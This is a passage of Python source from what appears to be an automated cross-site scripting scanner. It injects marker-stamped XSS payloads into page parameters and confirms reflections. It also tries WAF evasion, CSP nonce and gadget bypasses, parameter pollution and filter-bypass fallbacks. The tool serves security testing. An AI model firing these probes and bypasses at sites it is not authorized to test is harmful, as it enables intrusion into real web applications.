                # Pass the original url (without query params) for finding
                # creation so finding URLs stay clean, but pass params
                # separately so layers like import_map can detect
                # user-controlled reflection.
                if not redirected_doc:
                    advanced_layers.run_page_layers(self, req, url, page_text,
                                                    params=params)
                advanced_layers.run_request_layers(self, req, url, method,
                                                    params, data)
            except Exception as e:
                if self.verbose:
                    _log.debug(f"    [!] advanced layers error: {e}")
        # Phase 20-3: mark endpoint scan end.
        self.coverage.end_endpoint(url, method)

    def _scan_param_key_xss(self, req, url, method, params, data):
        """Probe reflection of the parameter NAME (Phase 261).

        Some endpoints render the received key list instead of a value
        (XSSMaze realworld-level5: ``Parameters: search``).  The normal
        value probe never sees its marker in the response and returns.
        Add one synthetic query/body key carrying a marked svg payload; if
        the key list is rendered raw, the semantic verifier confirms it.
        Bounded to one probe per carrier per endpoint, and called only when
        no value finding was produced.
        """
        carriers = []
        if params:
            carriers.append((params, False))
        if data and getattr(self, "json_body", None) is None:
            carriers.append((data, True))
        for mapping, is_body in carriers:
            original = next(iter(mapping))
            token = "xssk_" + secrets.token_hex(4)
            payload = f"<svg/onload=alert('{token}')>"
            probe_params = dict(params or {})
            probe_data = dict(data or {})
            if is_body:
                probe_data[payload] = "1"
            else:
                probe_params[payload] = "1"
            probe_params, probe_data = self._skip_filtered(
                probe_params, probe_data)
            try:
                resp = req.request(method, url,
                                   params=probe_params or None,
                                   data=probe_data or None)
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            text = resp.text or ""
            if token not in text:
                continue
            sel = ctx.analyze_all(text, token)
            context = sel["context"]
            v = verifier.verify_semantic(
                text, token, response_headers=dict(resp.headers))
            if not v["confirmed"]:
                continue
            if not verifier.payload_survived(text, payload):
                continue
            self.coverage.touch_layer(
                url, "L1_key_reflected", method,
                detail=f"probing param key '{original}'")
            self.coverage.record_param(
                url, original, in_body=is_body, method=method,
                confirmed=True)
            self._record(req, url, method, f"(key:{original})", is_body,
                         "reflected", context, payload, [], v, resp, token)
            self.coverage.record_finding(url, method)
            return

    # -- reflection layer --------------------------------------------------
    def _scan_param(self, req, url, method, params, data, param, is_body):
        if self.verbose:
            _log.debug(f"[*] probing param '{param}' ({'POST' if is_body else 'GET'})")
        # Phase 48: remember the endpoint's original inputs for this thread
        # so any confirmed finding can carry the CSRF/hidden fields the PoC
        # replay needs (see AdvancedLayerMixin._add).
        try:
            self._tl.reqctx = {
                "url": url,
                "method": method,
                "params": dict(params or {}),
                "data": dict(data or {}),
            }
        except Exception:
            pass
        self._check_cancel()
        # Phase 20-3: record L1 reflection probe for this param.
        self.coverage.touch_layer(url, "L1_reflected", method,
                                  detail=f"probing param '{param}'")
        self.coverage.record_param(url, param, in_body=is_body, method=method)
        marker = _stem_marker("xssm_") + secrets.token_hex(4)
        probe = self._set_param(params, data, param, marker, is_body)
        # Phase 185: the probe request must not carry names the operator
        # listed in --skip-param.  Phase 184 kept them out of the iteration
        # list only; they still rode along in every request this scanner
        # sent, including the dither request here and every page-level layer.
        send_params, send_data = self._skip_filtered(
            probe["params"], probe["data"])
        try:
            resp = req.request(method, url, params=send_params,
                               data=send_data)
            self._bump()
            self.coverage.record_request(url, method)
        except Exception as e:
            if self.verbose:
                _log.debug(f"    request failed: {e}")
            # Phase 180: a run of FAILING requests (a dying target -- the
            # #1 cancel trigger) must not outflank the cancel checkpoint,
            # which otherwise only exists on the success path (_bump).
            self._check_cancel()
            return
        if marker not in resp.text:
            # Phase 259: some apps change the CASE of the whole reflected
            # value (capitalize-first-letter, swapcase, titlecase words).
            # The marker's letters then no longer match byte-for-byte even
            # though the parameter is plainly reflected; detect that case-
            # only variant and keep scanning with its actual spelling so
            # context analysis still sees the real reflection.
            _low = (resp.text or "").lower()
            _mi = _low.find(marker.lower())
            if _mi != -1:
                reflected_marker = resp.text[_mi:_mi + len(marker)]
            else:
                reflected_marker = ""
            if not reflected_marker:
                # Phase 178c: a container param whose endpoint echoes only the
                # DECODED value shows nothing for a plain marker probe -- and
                # this early return ran before the pre-encode pipeline ever
                # saw the parameter.  Range3 /gob64 measured: base64 param,
                # decode-then-echo, 0 probes, silent FN.  Detect the container
                # from the ORIGINAL value and try wrapped payloads first.
                orig_value0 = (data.get(param) if is_body
                               else params.get(param)) or ""
                enc0 = (pre_mod.detect_structure(orig_value0)
                        if orig_value0 else "none")
                _encoded_ok = False
                if enc0 != "none":
                    _encoded_ok = self._try_pre_encoded(
                        req, url, method, params, data, param, is_body,
                        orig_value0, enc0, "html_element")
                    if _encoded_ok:
                        self.coverage.record_param(url, param, in_body=is_body,
                                                   method=method, confirmed=True)
                        self.coverage.record_finding(url, method)
                if not _encoded_ok:
                    # Phase 263: an endpoint can unconditionally decode a
                    # container while the ORIGINAL value ("a") is too short to
                    # look like one (XSSMaze realworld-encoding-level4 returns
                    # "Decode Error" for the plain marker).  Probe with
                    # base64(marker); if the decoded marker reflects, run the
                    # encoded-reflection fallback on the observed context.
                    # Phase 264: also probe base64(base64(marker)) for
                    # double-base64 endpoints (XSSMaze decode-level4).
                    _bm = base64.b64encode(
                        marker.encode("utf-8")).decode("ascii")
                    _bm2 = base64.b64encode(
                        _bm.encode("utf-8")).decode("ascii")
                    for _candidate in (_bm, _bm2):
                        _bp = self._set_param(params, data, param, _candidate,
                                              is_body)
                        _sp, _sd = self._skip_filtered(_bp["params"],
                                                       _bp["data"])
                        try:
                            _bresp = req.request(method, url, params=_sp,
                                                 data=_sd)
                            self._bump()
                            self.coverage.record_request(url, method)
                        except Exception:
                            _bresp = None
                        if (_bresp is not None
                                and marker in (_bresp.text or "")):
                            _bsel = ctx.analyze_all(_bresp.text, marker)
                            _bctx = _bsel["context"]
                            if _bctx in _ENCODED_REFLECTION_CONTEXTS:
                                self.coverage.record_param(
                                    url, param, in_body=is_body,
                                    method=method, reflected=True,
                                    context=_bctx)
                                if self._try_encoded_reflection(
                                        req, url, method, params, data,
                                        param, is_body, _bctx):
                                    self.coverage.record_param(
                                        url, param, in_body=is_body,
                                        method=method, confirmed=True)
                                    self.coverage.record_finding(url, method)
                            break
                if not _encoded_ok:
                    # Phase 267: an encoder that entity-encodes the FIRST
                    # N characters hides a short marker completely, so the
                    # endpoint looked non-reflective (XSSMaze
                    # encodingedge-level4).  Push the marker out of the
                    # window with a 10-digit prefix and, if it now reflects
                    # raw, fire the matching prefixed payload.
                    _pfx = "0000000000"
                    _pfp = self._set_param(params, data, param,
                                           _pfx + marker, is_body)
                    _pfsp, _pfsd = self._skip_filtered(_pfp["params"],
                                                       _pfp["data"])
                    try:
                        _pfresp = req.request(method, url, params=_pfsp,
                                              data=_pfsd)
                        self._bump()
                        self.coverage.record_request(url, method)
                    except Exception:
                        _pfresp = None
                    if (_pfresp is not None
                            and marker in (_pfresp.text or "")):
                        _pfsel = ctx.analyze_all(_pfresp.text, marker)
                        _pfctx = _pfsel["context"]
                        if _pfctx in _ENCODED_REFLECTION_CONTEXTS:
                            self.coverage.record_param(
                                url, param, in_body=is_body,
                                method=method, reflected=True,
                                context=_pfctx)
                            if self._try_prefix_window_payload(
                                    req, url, method, params, data, param,
                                    is_body, _pfctx):
                                self.coverage.record_param(
                                    url, param, in_body=is_body,
                                    method=method, confirmed=True)
                                self.coverage.record_finding(url, method)
                if not _encoded_ok:
                    if self._try_letter_stripped_js(
                            req, url, method, params, data, param, is_body):
                        self.coverage.record_param(
                            url, param, in_body=is_body,
                            method=method, confirmed=True)
                        self.coverage.record_finding(url, method)
                return  # not reflected -> skip
        else:
            reflected_marker = marker
        # Phase 177: classify EVERY reflection point of the marker, not
        # just the first.  A parameter echoed in a nav highlight AND inside
        # a script block used to be classified by whichever came first in
        # the byte stream -- typically the inert one -- so payloads shaped
        # for the live context were never sent.  `ctx.rank_contexts`
        # existed for this from the start but had zero callers; analyze_all
        # wraps it with the execution-priority tiebreak.  Single-reflection
        # pages get exactly the old answer.
        sel = ctx.analyze_all(resp.text, reflected_marker)
        context = sel["context"]
        extra_contexts = [c for c in sel["contexts"] if c != context][:2]
        # Phase 27-1: early-stop optimization.  When the marker is reflected
        # but HTML-ENCODED (e.g. &lt; instead of <), the server is applying
        # context-aware output encoding.  In that case, the vast majority of
        # payload variants will also be encoded and cannot execute.  We still
        # send a SMALL probe set (2 payloads) to catch encoding bugs (double
        # encoding, broken encoders, attribute-context escapes), but we skip
        # the full max_payloads * max_transforms budget that would otherwise
        # generate ~168 requests for a param that is almost certainly safe.
        # This cuts scan time on well-defended endpoints (like /safe) from
        # ~90s to ~2s without sacrificing detection on vulnerable ones.
        marker_escaped = self._is_marker_escaped(resp.text, reflected_marker)
        waf_info = wafmod.detect(resp)
        if waf_info["waf"]:
            with self._lock:
                if not self.waf_name:
                    self.waf_name = waf_info["waf"]
            # Phase 20-3: record L2 WAF-evade layer when a WAF is present
            # (the transform loop below dispatches WAF-evasion variants).
            self.coverage.touch_layer(url, "L2_waf_evade", method,
                                      detail=f"waf={waf_info['waf']}")
        if self.verbose:
            _log.debug(f"    reflected in context '{context}'")
        # Phase 20-3: update param coverage with reflection result + context.
        self.coverage.record_param(url, param, in_body=is_body, method=method,
                                   reflected=True, context=context)

        # Build candidate payloads for this context + cross-context polyglots.
        candidates, polies = self._build_candidates(context, marker_escaped)
        # Phase 31: reflection profile -- ONE sandwich probe reveals which
        # special characters survive the filter/encoder.  Payloads whose
        # critical characters are gone move to the back (stable reorder)
        # and transform chains that can restore them are tried first.
        transform_priority = None
        bases = candidates + polies
        # Phase 177: queue a small candidate slice for each additional
        # reflection context AFTER the primary queue.  The payload-loop cap
        # (effective_max) is untouched, so single-reflection behaviour and
        # request counts are identical; extras only fire when the primary's
        # payloads leave budget unspent.
        if extra_contexts:
            _seen = {b.get("payload") for b in bases if isinstance(b, dict)}
            for _xc in extra_contexts:
                for p in self._build_candidates(_xc, marker_escaped)[0]:
                    if isinstance(p, dict) and p.get("payload") not in _seen:
                        _seen.add(p.get("payload"))
                        bases.append(p)
        bases, transform_priority, profile = self._prioritize_bases(
            req, url, method, params, data, param, is_body,
            bases, context, marker_escaped)
        # Phase 188: keep the profile reachable at record time -- the
        # kxss-style meta-char triage belongs on the finding (report users
        # read it), not only in the queue ordering.
        _prof_store = getattr(self, "_reflection_profiles", None)
        if _prof_store is None:
            _prof_store = {}
            self._reflection_profiles = _prof_store
        _prof_store[(url, param)] = profile
        # Phase 96: RCDATA breakout surfacing.  When the marker reflected
        # inside <textarea>/<title>/<xmp>, direct injections are inert
        # (the verifier correctly rejects them) while the closing-tag
        # breakout is the one vector that actually fires on raw echo.
        # The corpus has no breakout payloads, so prepend generated
        # variants built from the top candidates -- zero extra probe
        # requests, the profile already knows.
        bases, _rcd_tag = rp_mod.surface_rcdata_breakouts(profile, bases)
        if _rcd_tag and self.verbose:
            _log.debug(f"    [rcdata] reflection inside <{_rcd_tag}> -> "
                       "breakout variants lead the queue")
        # Phase 95: profile-backed escape convergence.  ``is_marker_escaped``
        # looks at the characters ADJACENT to the marker, but for a plain
        # alphanumeric marker echoed inside an element body those neighbours
        # are the page's own structural characters, which no server encodes
        # -- so the Phase 27-1 check returned False on exactly the endpoints
        # it was written for and the convergence budget never kicked in
        # (escaped cases paid ~203 requests instead of ~10).  The sandwich
        # probe is authoritative: a working encoder must reflect the probed
        # characters as entities, and when every character REQUIRED to break
        # out of this context comes back encoded, converge exactly as if the
        # adjacent-entity check had fired.
        if (not marker_escaped
                and rp_mod.profile_says_encoded(profile, context)):
            marker_escaped = True
            if self.verbose:
                _log.debug("    [converge] sandwich profile proves the "
                           "encoder is solid -> shrinking budget")
        # Phase 27-1: when the marker is escaped, also cap the total payload
        # budget at 3 (2 candidates + 1 polyglot) so we don't iterate through
        # the full max_payloads budget on an encoded reflection.
        # Phase 34: structured-param pre-encoding (DalFox-style).  Values
        # carried in base64 / double-base64 / JSON / JWT containers never
        # see raw payloads -- the container must be re-wrapped or the app
        # decodes garbage.  A hit here skips the plain-text loop entirely.
        orig_value = (data.get(param) if is_body else params.get(param)) or ""
        enc_struct = pre_mod.detect_structure(orig_value)
        confirmed = False
        if enc_struct != "none":
            if self.verbose:
                _log.debug(f"    [pre-encode] param '{param}' uses {enc_struct}")
            confirmed = self._try_pre_encoded(
                req, url, method, params, data, param, is_body,
                orig_value, enc_struct, context)
            if confirmed:
                self.coverage.record_param(url, param, in_body=is_body,
                                           method=method, confirmed=True)
                self.coverage.record_finding(url, method)
        # Phase 35: CSP-aware budget gating.  A strict CSP (inline scripts
        # blocked and the analyzer found NO bypass path) makes inline
        # reflection payloads futile -- cut the budget to a small probe set
        # (same rationale as the Phase 27-1 encoded-marker early-stop) and
        # skip the position-shift fallback.  Bypassable / absent CSP keeps
        # the full budget.
        # Phase 35/36: CSP header extraction shared by the budget gate
        # and the nonce-leak exploitation below.
        csp_hdr = ""
        try:
            csp_hdr = resp.headers.get("Content-Security-Policy") or ""
        except Exception:
            csp_hdr = ""
        csp_strict = bool(csp_hdr) and csp_mod.is_strict_inline(csp_hdr)
        if csp_strict:
            self.coverage.touch_layer(url, "L1_csp_gate", method,
                                      detail="strict CSP -> inline budget cut")
            if self.verbose:
                _log.debug("    [csp] strict CSP detected -> budget cut")
        # Phase 36: CSP nonce-leak exploitation.  When a nonce CSP is in
        # place AND the nonce leaks near the reflection point, fire a
        # script carrying the REAL nonce.  The verifier allowlists the
        # nonce against the response's own CSP header, so a server that
        # rotates nonces per request cannot be falsely confirmed.
        if not confirmed and csp_hdr:
            confirmed = self._try_csp_nonce(
                req, url, method, params, data, param, is_body,
                csp_hdr, resp.text, reflected_marker, context) or confirmed
        # Phase 187: CSP gadget chain.  A strict script-src that still
        # allowlists a known gadget host (JSONP endpoint, Angular CDN, ...)
        # re-opens script execution; inline payloads cannot confirm it (CSP
        # blocks them) and only a browser can (the JSONP token rides a src
        # attribute, so no static verdict is honest).  Attempted before the
        # generic payload loop -- on such pages that loop is futile.
        # Phase 267 follow-up: JSONP responses (application/javascript) have
        # no HTML context; even when the reflection profile marks the marker
        # "escaped" because the callback sits in a JS expression, a bare
        # danger-call callback executes.  XSSMaze callback-level1 wraps the
        # callback as ``/**/ typeof CALLBACK === 'function' && CALLBACK(...)``,
        # which the HTML-context fallback table never reaches.
        try:
            _js_ct = (resp.headers.get("Content-Type") or "").lower()
        except Exception:
            _js_ct = ""
        if (not confirmed and ("javascript" in _js_ct or "ecmascript" in _js_ct)):
            confirmed = self._try_js_mime_jsonp(
                req, url, method, params, data, param, is_body)
        if not confirmed and csp_hdr and context:
            confirmed = self._try_csp_gadget(
                req, url, method, params, data, param, is_body,
                csp_hdr, context) or confirmed
        if marker_escaped:
            effective_max = 3
        elif csp_strict:
            effective_max = 4
        else:
            effective_max = self.max_payloads
        tried = 0
        for base in ([] if confirmed else bases):
            if tried >= effective_max:
                break
            self._check_cancel()
            tried += 1
            # Phase 20-3: record the payload class being dispatched.
            pc_name = base.get("context", context) if isinstance(base, dict) else context
            self.coverage.record_param(url, param, in_body=is_body,
                                       method=method,
                                       payload_class=pc_name,
                                       payloads_sent=1)
            if self._try_payload(req, url, method, params, data, param, is_body,
                                 base["payload"], context, waf_info,
                                 max_transforms_override=2 if marker_escaped else None,
                                 transform_priority=transform_priority):
                # Phase 20-3: mark this param as confirmed.
                self.coverage.record_param(url, param, in_body=is_body,
                                           method=method, confirmed=True)
                self.coverage.record_finding(url, method)
                confirmed = True
                break  # one confirmed finding per param is enough
        # Phase 262: quote-escaping / quote-stripping JS contexts destroy the
        # standard alert('token') stamp -- retry the small JS breakout set
        # with the quote-free regex stamp before moving to the fallback layers.
        if not confirmed and not marker_escaped and not csp_strict:
            confirmed = self._try_quote_free_js(
                req, url, method, params, data, param, is_body, context)
        # Phase 263: nested URL / HTML-entity / Base64+URL decode stacks in
        # markup contexts do not advertise a WAF, so the WAF-gated
        # multi-encode chains never ran; try the three bounded shapes here.
        # Phase 267: even when the sandwich profile claims the encoder is
        # solid (ASCII < > stripped), retry the single fullwidth chain --
        # XSSMaze unicode-level2 strips ASCII angles and NFKC-normalizes
        # fullwidth punctuation, which profile_says_encoded misreads as a
        # solid HTML encoder.
        if (not confirmed and not csp_strict
                and context in _ENCODED_REFLECTION_CONTEXTS):
            if not marker_escaped:
                confirmed = self._try_encoded_reflection(
                    req, url, method, params, data, param, is_body, context)
            else:
                confirmed = self._try_encoded_reflection(
                    req, url, method, params, data, param, is_body, context,
                    chains=("fullwidth_angles",))
        # Phase 264: single-pass tag-regex filters drop COMPLETE tags only.
        # Leave the tag unterminated with a trailing space and let the page's
        # own trailing markup supply the `>` (XSSMaze edgefilter-level2).
        if (not confirmed and not marker_escaped and not csp_strict
                and context == "html_element"):
            confirmed = self._try_unterminated_tag(
                req, url, method, params, data, param, is_body, context)
        # Phase 266: marker reflected inside an open tag after angle brackets
        # were stripped (<div REFLECTION>); try event attributes that survive
        # common handler denylists, including a single-pass denylist rejoin.
        if (not confirmed and not csp_strict
                and context == "html_element"):
            _ev_text = resp.text or ""
            _ev_idx = _ev_text.find(reflected_marker or marker)
            _ev_in_tag = (
                _ev_idx >= 0
                and _ev_text.rfind("<", 0, _ev_idx)
                > _ev_text.rfind(">", 0, _ev_idx)
            )
            if _ev_in_tag:
                confirmed = self._try_event_attr_fallbacks(
                    req, url, method, params, data, param, is_body, context)
        # Phase 267/268: CSP external-script inclusion.  Wildcard CSP allows
        # ``<script src=//attacker/...>``; ``script-src 'self'`` allows a
        # same-origin/relative script URL (XSSMaze nonce-level3 needs an
        # attribute breakout first).  Verifier allowlists the src against
        # every enforcing CSP, using the response URL for relative/'self'.
        _csp_ext_ctxs = (
            "html_element", "url_href", "html_attribute_dq",
            "html_attribute_sq", "html_attribute_noquote", "meta_refresh",
        )
        if not confirmed and csp_hdr and context in _csp_ext_ctxs:
            confirmed = self._try_csp_external_script(
                req, url, method, params, data, param, is_body, context)
        if not confirmed and not marker_escaped and not csp_strict:
            confirmed = self._try_filter_bypass_fallbacks(
                req, url, method, params, data, param, is_body, context)
        # Phase 33: parameter position shifting (Burp-style).  WAFs often
        # guard only the parameter's ORIGINAL location (query or body).
        # When a WAF is present and nothing confirmed, re-fire the top
        # payloads with the parameter cloned into the OTHER location --
        # the flipped is_body makes _set_param place it there.  Small
        # fixed budget (3 payloads x capped transforms) keeps cost low.
        if (not confirmed and not marker_escaped and not csp_strict
                and waf_info and waf_info.get("waf")):
            self._try_position_shift(
                req, url, method, params, data, param, is_body,
                bases, context, waf_info, transform_priority)
        # Phase 193: HPP (HTTP Parameter Pollution, dalfox --hpp parity).
        # Same parameter sent TWICE -- first occurrence benign, second the
        # payload.  Backends disagree about which occurrence wins (PHP/ASP
        # take the last, some stacks the first) while a filter that inspects
        # only the first occurrence sees the benign value and passes the
        # request through.  Same WAF gate as the position shift, and the
        # standard ladder has already failed here.
        if (not confirmed and not marker_escaped and not csp_strict
                and waf_info and waf_info.get("waf")):
            confirmed = self._try_hpp(
                req, url, method, params, data, param, is_body,
                bases, context) or confirmed
        # Phase 267: duplicate parameters already visible in the entry URL
        # (XSSMaze hpp-level1: ?query=safe&query=a -- page displays the
        # FIRST, filter checks the LAST).  The WAF-gated _try_hpp above only
        # sends benign-first/payload-last and only when a WAF is detected;
        # when the URL itself carries a duplicate we also try payload-first/
        # clean-last, which is the ordering this class of backend needs.
        if (not confirmed and not marker_escaped and not csp_strict
                and not is_body):
            confirmed = self._try_hpp_first_wins(
                req, url, method, params, data, param, is_body,
                bases, context) or confirmed
        # L5 Blind XSS: inject out-of-band callback payloads when an OOB
        # listener is configured. Confirmation happens later in collect_oob().
        if self.oob:
            self.coverage.touch_layer(url, "L5_blind_oob", method,
                                      detail=f"param='{param}'")
            self._inject_blind(req, url, method, params, data, param, is_body)
        # L7 Advanced detection layers (Phase 1+): run only when the marker
        # was reflected -- if not reflected, there's nothing to mutate /
        # clobber / template-inject against.
        self._run_advanced_layers(req, url, method, params, data, param,
                                  is_body, reflected_marker, resp.text)

    # ------------------------------------------------------------------
    # _scan_param phase helpers (extracted 2026-09; behaviour-preserving)
    # ------------------------------------------------------------------

    def _build_candidates(self, context: str, marker_escaped: bool):
        """Build candidate payloads for a reflection context + polyglots.

        Phase 19: sample broadly across related corpora so the 1000+ payload
        corpus is actually exercised within the max_payloads budget.
        Phase 27-1: when the marker is HTML-encoded, drastically reduce the
        payload budget and skip cross-context expansion -- the server is
        output-encoding, so only a couple of probes are needed to confirm
        the encoder is solid.
        """
        def _sample(ctx_name: str, n: int) -> list[dict]:
            """Take up to n payloads from a context, spread across the list."""
            ps = payloads.by_context(ctx_name)
            if len(ps) <= n:
                return ps
            # Even stride sampling so we get diverse shapes, not just the
            # first n entries.
            step = len(ps) / n
            return [ps[int(i * step)] for i in range(n)]

        if marker_escaped:
            primary_budget = 2  # minimal probe set for encoded reflections
        else:
            primary_budget = max(6, self.max_payloads // 2)
        candidates = _sample(context, primary_budget)
        if not marker_escaped:
            # A reflection in an href/src attribute can also be exploited
            # with a javascript: URI, so try those too.
            if context in ("url_href", "meta_refresh"):
                candidates = candidates + _sample("url_javascript", 4)
                # data: URI is a sibling scheme that often works in href/src.
                candidates = candidates + _sample("data_uri", 3)
            # SVG/Math reflections: prefer their dedicated payloads, but also try
            # generic element-body payloads so we never miss a working vector.
            if context in ("svg_context", "math_context"):
                candidates = candidates + _sample("html_element", 4)
            # Template-expression reflection: also try Vue-style template payloads
            # and the dedicated framework template corpora (Angular/Vue/Svelte/
            # Mustache/Ember/etc.) so sandbox-escape shapes get exercised.
            if context in ("template_angular", "template_vue"):
                candidates = (candidates
                              + _sample("template_vue", 2)
                              + _sample("framework_angular", 3)
                              + _sample("framework_vue", 3)
                              + _sample("framework_mustache", 2))
            # CDATA reflection: the breakout lands in a script-block context.
            if context in ("cdata",):
                candidates = candidates + _sample("script_block", 4)
            # html_element reflection: also draw from the new HTML-shaped corpora
            # (DOM clobber, HTML5 tags, dangling markup, error page, script
            # gadgets, header reflection, path XSS, markdown HTML) so the new
            # 700+ payloads are actually exercised by the engine.
            if context == "html_element":
                candidates = (candidates
                              + _sample("dom_clobber", 2)
                              + _sample("html5_new", 2)
                              + _sample("dangling_markup", 1)
                              + _sample("script_gadget", 2)
                              + _sample("markdown", 2)
                              + _sample("framework_react", 1)
                              + _sample("framework_svelte", 1)
                              # Phase 189: PortSwigger cheat-sheet events
                              # (no-interaction handlers: hashchange,
                              # pageshow, animation/transition family,
                              # onsecuritypolicyviolation, ...).  Small
                              # slice -- they ride leftover budget only.
                              + _sample("portswigger_events", 2)
                              # Phase 193: requires-interaction handlers
                              # (pointer/mouse/clipboard/drag family) --
                              # live attributes once reflected; the headless
                              # verifier dispatches the synthetic events.
                              + _sample("interaction_events", 2))
            # script_block reflection: also draw from script-shaped corpora
            # (service worker / postMessage / JSONP / prototype gadgets).
            if context == "script_block":
                candidates = (candidates
                              + _sample("service_worker", 2)
                              + _sample("postmessage_source", 2)
                              + _sample("prototype_gadget", 2))
            # CSS context: also try the dedicated CSS exfiltration payloads.
            if context == "css_context":
                candidates = candidates + _sample("css_exfil", 3)
        polies = [p for p in payloads.all_polyglots()
                  if context in p.get("contexts", [])]
        return candidates, polies

    def _prioritize_bases(self, req, url, method, params, data, param,
                          is_body, bases, context, marker_escaped):
        """Phase 31/32: reflection-profile prioritization + generative
        payloads.  Returns (bases, transform_priority, profile) -- the
        profile is None when skipped (escaped marker) or probe failed;
        Phase 95 consumes it for the escape-convergence re-check."""
        transform_priority = None
        if marker_escaped:
            return bases, transform_priority, None
        profile = self._probe_reflection_profile(
            req, url, method, params, data, param, is_body)
        if profile is not None and not profile["full_reflection"]:
            bases = rp_mod.prioritize_payloads(profile, bases)
            transform_priority = rp_mod.prioritize_transforms(profile)
            # Phase 32: generative payloads built from SURVIVING chars
            # only -- they can slip past the filter that blocks the
            # corpus entries, so they lead the queue (dedup'd).
            gen_pls = gen_mod.generate(profile, context)
            if gen_pls:
                known = {b.get("payload") for b in bases}
                bases = ([g for g in gen_pls
                          if g["payload"] not in known] + bases)
        return bases, transform_priority, profile

    def _try_csp_nonce(self, req, url, method, params, data, param,
                       is_body, csp_hdr: str, resp_text: str, marker: str,
                       context: str):
        """Phase 36: exploit a CSP nonce leaked near the reflection point.

        Fires a script carrying the REAL nonce; the verifier allowlists the
        nonce against the response's own CSP header, so a server that
        rotates nonces per request cannot be falsely confirmed.
        Returns True when a finding was added.
        """
        try:
            _nonces = csp_mod.extract_nonces_from_csp(csp_hdr)
        except Exception:
            _nonces = []
        if not _nonces:
            return False
        try:
            _near = csp_mod.detect_nonce_near_marker(
                csp_hdr, resp_text or "", marker)
        except Exception:
            return False
        if not _near.get("nonce_exposed_near_marker"):
            return False
        _n = _near.get("nonce_value") or _nonces[0]
        _token = "xssv_" + secrets.token_hex(4)
        _npay = (f"<script nonce='{_n}'>"
                 f"alert('{_token}')</script>")
        _nprobe = self._set_param(params, data, param, _npay, is_body)
        _nresp = None
        try:
            _nresp = req.request(method, url, params=_nprobe["params"],
                                 data=_nprobe["data"])
            self._bump()
            self.coverage.record_request(url, method)
        except Exception:
            pass
        _ok = False
        if _nresp is not None:
            self.coverage.touch_layer(
                url, "L7_nonce_bypass", method,
                detail="nonce leaked near reflection -> "
                       "same-nonce script injected")
            _nv = verifier.verify_semantic(
                _nresp.text or "", _token,
                response_headers=dict(_nresp.headers))
            _ok = bool(_nv["confirmed"])
        if not _ok:
            return False
        # The proof here is `verify_semantic` on the injected response: the
        # nonce-bearing payload landed in an executable context.  No browser ran
        # it, so "executed" overstated the claim, and the tier says so plainly.
        _cls, _conf, _det = _grade_evidence(None, "high", (
            "CSP nonce leaked near the reflection "
            "point; injected script carrying the "
            "page nonce rendered in an executable context"))
        self._add(Finding(**{
            "url": url, "method": method, "param": param,
            "type": "reflected", "context": context,
            "payload": _npay,
            "transform": ["csp_nonce_leak"],
            "severity": "high",
            "confidence": _conf,
            "detail": _det,
            "evidence_class": _cls,
            "headless": None,
            "proof": _proof(_nresp, method, param, _npay),
        }))
        if self.verbose:
            _log.debug("    [+] CSP nonce leak exploited")
        return True

    def _try_csp_gadget(self, req, url, method, params, data, param,
                        is_body, csp_hdr: str, context: str):
        """Phase 187: exploit a CSP allowlist that whitelists a script gadget.

        Nuclei ships ~190 csp-bypass templates (renniepak/CSPBypass corpus)
        whose flow is exactly this: read the CSP header, match the allowlisted
        host against a known gadget endpoint, inject the gadget payload, watch
        for the dialog.  This scanner already KNEW the gadget table; the chain
        now runs it against the reflection points the L1 loop already found,
        confirmed by the same headless path as every other reflected finding.

        Attempted regardless of headless: framework-gadget payloads (Angular
        template expressions) confirm statically via the same
        ``template_angular`` machinery the corpus uses; JSONP-shaped payloads
        (token rides a ``src`` attribute -- no static verdict is honest) need
        the browser and are only confirmed when headless is available.
        Capped at two gadget payloads per (url, param); the gadget set itself
        is param-independent, the reflection it rides is not.
        Returns True when a finding was added.
        """
        tried = getattr(self, "_csp_gadget_tried", None)
        if tried is None:
            tried = set()
            self._csp_gadget_tried = tried
        key = (url, param)
        if key in tried:
            return False
        tried.add(key)
        if not csp_mod.gadget_chain_relevant(csp_hdr):
            return False
        try:
            _gadgets = csp_mod.gadget_bypass_payloads(csp_hdr)
        except Exception:
            return False
        for _g in _gadgets[:2]:
            self._check_cancel()
            _token = "xssv_" + secrets.token_hex(4)
            _pay = verifier.mark(_g["payload"], _token)
            if _pay == _g["payload"]:
                # Nothing stampable -> no dialog can be attributed to this
                # payload; verifying it could only produce a non-proof.
                continue
            _probe = self._set_param(params, data, param, _pay, is_body)
            _resp = None
            try:
                _resp = req.request(method, url, params=_probe["params"],
                                    data=_probe["data"])
                self._bump()
                self.coverage.record_request(url, method)
            except Exception:
                continue
            if _resp is None or _token not in (_resp.text or ""):
                continue
            self.coverage.touch_layer(
                url, "L7_csp_gadget", method,
                detail=f"CSP allowlists '{_g['host']}' "
                       f"-> {_g['gadget']}")
            _headless = None
            _nv = None
            try:
                _nv = verifier.verify_semantic(
                    _resp.text or "", _token,
                    response_headers=dict(getattr(_resp, "headers", None)
                                          or {}))
            except Exception:
                _nv = None
            # Phase 270: an external-script static verdict is not proof the
            # allowlisted JSONP gadget executed -- only headless measures it.
            _nv_static = (bool((_nv or {}).get("confirmed"))
                          and (_nv or {}).get("context") != "external_script")
            if not _nv_static:
                # Framework gadgets confirmed above; JSONP-shaped payloads
                # (token rides a src attribute) have no honest static verdict
                # -- only a browser can measure them, and without one the
                # static csp_bypass finding from _scan_csp stays the ceiling.
                if not getattr(self, "use_headless", False):
                    continue
                try:
                    _headless = verifier.verify_headless(
                        url, method,
                        params=None if is_body else _probe["params"],
                        data=_probe["data"] if is_body else None,
                        headers=dict(getattr(getattr(req, "session", None),
                                             "headers", {}) or {}),
                        token=_token,
                        auth_local_storage=self.auth_local_storage)
                except Exception:
                    _headless = None
                if not (_headless or {}).get("confirmed"):
                    # No dialog: the gadget host may be unreachable or the
                    # reflection inert.  Stay silent.
                    continue
            if _headless:
                _proof_txt = ("executed in a real browser (dialog carried "
                              "the probe token)")
            else:
                _proof_txt = ("landed in an executable context "
                              "(Angular-style template expression)")
            _cls, _conf, _det = _grade_evidence(
                _headless, "high",
                (f"CSP allowlists '{_g['host']}' which hosts "
                 f"{_g['gadget']}; the gadget payload reflected and "
                 f"{_proof_txt}"),
                model_judged=_headless is None)
            self._add(Finding(**{
                "url": url, "method": method, "param": param,
                "type": "reflected",
                "context": ((_nv or {}).get("context")) or context,
                "payload": _pay,
                "transform": ["csp_gadget"],
                "severity": "high",
                "confidence": _conf,
                "detail": _det,
                "evidence_class": _cls,
                "headless": _headless,
                "param_in": "body" if is_body else "query",
                "proof": _proof(_resp, method, param, _pay),
            }))
            self.coverage.record_finding(url, method)
            if self.verbose:
